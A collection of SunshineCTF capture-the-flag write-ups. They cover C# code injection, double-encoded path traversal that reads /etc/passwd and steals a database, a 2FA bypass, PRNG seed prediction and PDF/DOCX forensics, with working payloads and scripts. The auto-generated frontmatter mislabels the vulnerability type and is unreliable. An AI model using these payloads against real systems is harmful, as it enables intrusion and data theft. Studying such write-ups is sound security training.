---
title: "SunshineCTF 2025 - Writeups"
contest: "SunShineCTF-2025_Writeups"
year: "2025"
difficulty: "medium"
vuln_type: "web_sqli"
attack_chain: "nc astrojit.sunshinectf.games 25006 → {System.String.Join(\",\",System.IO.Directory.GetFiles(\".\"))} → Connect in guest mode:"
key_payload: "curl -s https://asteroid.sunshinectf.games/robots.txt"
one_liner: "SunshineCTF 2025 - Writeups"
lesson: "- Path blacklists are not a defense. Normalise requests and whitelist permitted directories instead.
- Development backups in web roots (`*.html~`) routinely leak real secrets.
- Multi-factor authentication fails if the factor data is stored in the same compromise-able database.
- `/proc/self/cwd/` is a reliable anchor once you can read arbitrary files on Linux-based containers."
quality: "medium"
full_path: "SunShineCTF-2025_Writeups-SunshineCTF 2025 - Writeups.full.md"
meta_path: "SunShineCTF-2025_Writeups-SunshineCTF 2025 - Writeups.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "SunshineCTF 2025 - Writeups"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 24
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/muralikrish9/SunShineCTF-2025_Writeups/blob/main/README.md"
wp_author: "muralikrish9"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（SunShineCTF-2025_Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: SunShineCTF-2025_Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# SunshineCTF 2025 - Writeups

# SunshineCTF 2025 - Writeups



---

## AstroJIT AI CTF Writeup

### Challenge Summary
AstroJIT AI is a remote PowerShell application that JIT-compiles user-provided "weight" lists into C#. The service exposes a menu with options to register weights, chat with the AI, train on emails, inspect weights, and exit. Guest access skips the API token requirement, letting us interact with every menu item.

### Recon
- Submitting a simple payload like `{1,2,3}` to option 1 succeeds and returns to the menu.
- Feeding `{nan}` breaks compilation. PowerShell prints the generated C# source from `/app/evil_corp_ai.ps1`, confirming our input is spliced into `new[]{ ... }` within `CalculatePrecompiledWeights()`.
- The leaked source reveals only semicolons are stripped; otherwise, the payload becomes a raw C# expression evaluated inside the trusted app domain.

### Vulnerability
Because the service compiles our brace-delimited values directly into a C# array literal, we can supply arbitrary expressions. No sandboxing prevents filesystem access from within the compiled code, and the later "Weight Debugging" option echoes the evaluated results without the censorship logic that filters the chat bot output.

### Exploitation Steps
1. Connect in guest mode:
   ```bash
   nc astrojit.sunshinectf.games 25006
   ```
2. Choose option 1 (Register Weights) and submit a discovery payload, for example:
   ```
   {System.String.Join(",",System.IO.Directory.GetFiles("."))}
   ```
   This lists local files, revealing `flag.txt`.
3. Re-run option 1 with a read payload:
   ```
   {System.IO.File.ReadAllText("flag.txt")}
   ```
4. Choose option 4 (Weight Debugging). The service prints the stored weight for `a`, which now contains the flag.

### Automation Snippet
```python
import telnetlib

HOST, PORT = 'astrojit.sunshinectf.games', 25006

with telnetlib.Telnet(HOST, PORT) as t:
    t.read_until(b'use guest mode: ')
    t.write(b'\n')
    t.read_until(b'Enter an option: ')
    t.write(b'1\n')
    t.read_until(b'Weights: ')
    t.write(b'{System.IO.File.ReadAllText("flag.txt")}\n')
    t.read_until(b'Enter an option: ')
    t.write(b'4\n')
    print(t.read_until(b'Enter an option: ').decode())
```

### Flag
```
sun{evil-corp-one-uprising-at-a-time-folks-may-be-evil-but-do-not-get-burnt-out-just-burn-the-building-down-before-you-go-we-need-the-insurance-money}
```

### Takeaways
- Treat any user-controlled strings that reach `Add-Type` in PowerShell as code; expression-level sanitisation is mandatory.
- Attempted censorship applied only to chat responses, leaving other functionality (like weight debugging) as a clean data exfiltration channel.
- Even without semicolons, C# expressions provide ample surface for file I/O and other privileged actions when executed in-process.

---

# Lunar File Invasion – SunshineCTF 2025

> Target: `https://asteroid.sunshinectf.games`
> Rule: “Fuzzing is NOT allowed” – only precise requests.

## Overview
We pivot from web recon → credential reuse → double-encoded traversal → SQLite exfiltration → 2FA bypass → flag. Every action below was re-run and validated on the live service.

---

## Step 1 – Recon the Public Surface
1. Pull `robots.txt` to enumerate intentionally hidden paths:
   ```bash
   curl -s https://asteroid.sunshinectf.games/robots.txt
   ```
   This highlights `/.gitignore_test` – an obvious misconfiguration.
2. Decode `/.gitignore_test`, which is served as newline-separated ASCII codes:
   ```powershell
   (Invoke-WebRequest 'https://asteroid.sunshinectf.games/.gitignore_test').Content -split "`n" |
     Where-Object { $_ -ne '' } |
     ForEach-Object {[char][int]$_} -join ''
   ```
   Output lists Emacs backups such as `/index/static/login.html~`.
3. Download the backup login page. It reveals hard-coded admin credentials meant to be removed before deploy:
   ```html
   <input value="admin@lunarfiles.muhammadali" type="text" name="email">
   <input value="jEJ&(32)DMC<!*###" type="text" name="password">
   ```

**Result:** We now own a valid username/password pair.

---

## Step 2 – Log In (CSRF-Aware)
1. Fetch the live login form to capture the per-request CSRF token.
2. Submit the leaked credentials with that token. Example Python (used during the rerun):
   ```python
   import re, requests

   base = "https://asteroid.sunshinectf.games"
   sess = requests.Session()

   login_page = sess.get(f"{base}/login")
   csrf = re.search(r'name="csrf_token" value="([^"]+)"', login_page.text).group(1)

   sess.post(f"{base}/login", data={
       'email': 'admin@lunarfiles.muhammadali',
       'password': 'jEJ&(32)DMC<!*###',
       'csrf_token': csrf,
   })  # -> 302 to /2FA
   ```

**Result:** Credentials are accepted, but the workflow halts at `/2FA` (10-digit pin required).

---

## Step 3 – Bypass the Download Filter
The admin UI exposes `/admin/download/<path>`. Straightforward `../` raises `err_msg=[ Succession of '../../' detected, forbidden ]`, proving the server only blacklists the literal substring `'../../'`.

1. Craft a traversal gadget that survives decoding: `..%252F.%252F`
   - URL-decoding once → `.././`
   - Canonical resolution → `../`
2. Repeat the gadget ten times to climb out of the storage root and land at `/proc/self/cwd/` (the container’s working directory).
3. Request a known file to confirm the bypass. The response is wrapped in the admin HTML, but the file lands inside the `<pre>` element; extract it or simply view source.
   ```python
   gadget = "..%252F.%252F" * 10
   path = gadget + 'proc%252Fself%252Fcwd%252Fetc%252Fpasswd'
   resp = sess.get(f"{base}/admin/download/{path}")
   # Use BeautifulSoup / regex to pull the <pre> block and you’ll see the Linux passwd contents.
   ```

**Result:** We can read arbitrary files reachable from the container’s CWD despite the blacklist.

---

## Step 4 – Steal the SQLite Database
`models.py` (available through the same gadget) shows the site using `sqlite:///database.db` for users and file metadata.

1. Download the ORM definitions for context:
   ```python
   models = sess.get(f"{base}/admin/download/{gadget}proc%252Fself%252Fcwd%252Fmodels.py").text
   ```
2. Exfiltrate the database itself:
   ```python
   db_bytes = sess.get(f"{base}/admin/download/{gadget}proc%252Fself%252Fcwd%252Fdatabase.db").content
   open('database_remote.db', 'wb').write(db_bytes)
   ```
3. Inspect locally to recover the MFA pin:
   ```python
   import sqlite3

   with sqlite3.connect('database_remote.db') as conn:
       print(conn.execute('SELECT email, pin FROM users').fetchall())
       # [('admin@lunarfiles.muhammadali', '8109267091')]
   ```

**Result:** The 2FA secret is stored alongside credentials — pin `8109267091`.

---

## Step 5 – Clear 2FA
1. Load `/2FA` to obtain the second CSRF token.
2. Submit the recovered pin with that token:
   ```python
   twofa = sess.get(f"{base}/2FA")
   csrf2 = re.search(r'name="csrf_token" value="([^"]+)"', twofa.text).group(1)

   sess.post(
       f"{base}/2FA",
       data={'pin': '8109267091', 'csrf_token': csrf2},
       allow_redirects=False,
   )  # -> 302 /admin/dashboard
   ```

**Result:** Session is now fully authenticated as the administrator.

---

## Step 6 – Retrieve the Flag
With the same traversal technique we can touch the intentionally hidden flag file.

```python
flag_path = gadget + 'proc%252Fself%252Fcwd%252FFLAG%252Fflag.txt'
flag_resp = sess.get(f"{base}/admin/download/{flag_path}")
print(flag_resp.text.strip())
# sun{lfi_blacklists_ar3_sOo0o_2O16_8373uhdjehdugyedy89eudioje}
```

**Final Flag:** `sun{lfi_blacklists_ar3_sOo0o_2O16_8373uhdjehdugyedy89eudioje}`

---

## Lessons Learned
- Path blacklists are not a defense. Normalise requests and whitelist permitted directories instead.
- Development backups in web roots (`*.html~`) routinely leak real secrets.
- Multi-factor authentication fails if the factor data is stored in the same compromise-able database.
- `/proc/self/cwd/` is a reliable anchor once you can read arbitrary files on Linux-based containers.

## SunshineCTF 2024 - Numbers Game Writeup

### Challenge Overview
- Category: Reverse Engineering
- Binary: numbers-game (64-bit PIE ELF)
- Service: nc chal.sunshinectf.games 25101
- The prompt teased a ridiculous number of fingers, pointing to a deterministic solution hidden in the binary.

### Initial Recon
1. Ran the binary locally to observe the banner and input flow.
2. Used objdump -d and section dumps to follow control flow and find embedded strings.
3. Located the success path that issues `system("cat flag.txt")` after comparing an unsigned integer.

### Reversing the Core Logic
```c
srand(time(NULL));
long r1 = rand();
long r2 = rand();
long r3 = rand();
unsigned long target = (r1 & 0x7fffffff)
                     | ((unsigned long)(r2 & 0x7fffffff) << 31)
                     | ((unsigned long)(r3 & 0x3) << 62);
scanf("%llu", &guess);
if (guess == target)
    system("cat flag.txt");
```
- The seed comes straight from `time(NULL)`, so the server and client share nearly identical seeds.
- Combining three consecutive `rand()` outputs into a 64-bit value is still predictable once the seed is known.

### Exploit Strategy
1. Reproduce glibc's PRNG locally via `ctypes.CDLL("libc.so.6")` to access `srand` and `rand`.
2. Recalculate the target value using the current timestamp (optionally scan a few surrounding seconds for skew).
3. Connect to the remote socket, submit the guess, and retry quickly until the remote seed matches the local one.

### Solver Script
```python
#!/usr/bin/env python3
import socket
import time
import ctypes

HOST, PORT = "chal.sunshinectf.games", 25101
libc = ctypes.CDLL("libc.so.6")

def compute_target(seed: int) -> int:
    libc.srand(seed)
    r1, r2, r3 = libc.rand(), libc.rand(), libc.rand()
    value  = (r1 & 0x7fffffff)
    value |= (r2 & 0x7fffffff) << 31
    value |= (r3 & 0x3) << 62
    return value & 0xffffffffffffffff

while True:
    with socket.create_connection((HOST, PORT)) as sock:
        banner = sock.recv(4096)
        seed = int(time.time())
        guess = compute_target(seed)
        sock.sendall(f"{guess}\n".encode())
        response = sock.recv(4096)
        print(banner.decode(errors="ignore"))
        print(response.decode(errors="ignore"))
        if b"sun{" in response:
            break
    time.sleep(0.2)
```

### Result
```
sun{I_KNOW_YOU_PLACED_A_MIRROR_BEHIND_ME}
```

### Takeaways
- PRNGs seeded with low-entropy values such as the current Unix time are trivial to predict.
- Combining multiple `rand()` outputs does not add security when the seed is guessable.
- Inspecting for system calls or file I/O in reversing challenges often uncovers the win condition immediately.

---

## Intergalactic Copyright Infringement — Forensics Writeup

**Category:** Forensics  
**Points:** 455  
**Author:** tsuto  
**Flag format:** `sun{...}`

### Summary
We were given a PDF named `prettydeliciouscakes.pdf` with the hint:

> “This cake is out of this world! … something else is out of place too. Note: This is not a steganography challenge.”

The PDF contains an embedded file (not an image-stego payload). The embedded file is a short JavaScript-like text that holds a Base64-encoded string. Decoding that string yields the flag.

**Flag:** `sun{p33p_d1s_fl@g_y0!}`

### Files
- `prettydeliciouscakes.pdf` (provided)

### Tools and environment
- Hex viewer or `strings` to triage the PDF
- PDF object inspection (manual or with a parser)
- Python (for quick extraction/decompression of streams)

I used a minimal Python script to extract embedded objects and inspect their streams.

### Methodology
1. Sanity checks: look for `/EmbeddedFile`, `/Names`, `/AA`.
2. Scan the PDF structure; in this PDF, `/EmbeddedFile` and `/Names` are present.
3. Extract the embedded stream; decompress `FlateDecode` if present.
4. Decode the Base64 payload.

Example embedded content:
```
const data = 'c3Vue3AzM3BfZDFzX2ZsQGdfeTAhfQ==';
```
Decodes to:
```
sun{p33p_d1s_fl@g_y0!}
```

### Lessons learned
- When a challenge says “not steganography,” believe it. PDFs can carry embedded files or actions that are easy to miss if you only inspect images.
- Check PDF object trees for `/EmbeddedFile`, `/Names`, `/AA`, `/OpenAction`, and filters like `/FlateDecode` that you may need to decompress.

---

## t0le t0le — Forensics Challenge Writeup

### Challenge Description
We were given a suspicious DOCX file from a CCDC inject. The business team member seemed obsessed with a cat image, but the note explicitly stated that this is not a steganography challenge. The flag format was specified as `sun{}`.

### Step 1: Inspect the DOCX File
A `.docx` is just a ZIP archive. Unzipping it revealed the usual `word/` directory structure. Inside, there was an interesting file:
```
word/embeddings/oleObject1.bin
```
This suggested an embedded OLE object.

### Step 2: Examine the OLE Object
Opening `oleObject1.bin` revealed a ROT13-able string:
```
fha{g0yr_g0yr_zl_o3y0i3q!}
```

### Step 3: Decode the Hidden String
The challenge text inside the document mentioned “tOle tOle my beloved,” hinting at ROT13. Applying ROT13 produced:
```
sun{t0le_t0le_my_b3l0v3d!}
```

### Step 4: Verify
- Format matches `sun{}`.
- Transformation is supported by the hint.
- No image stego required.

### Final Flag
```
sun{t0le_t0le_my_b3l0v3d!}
```
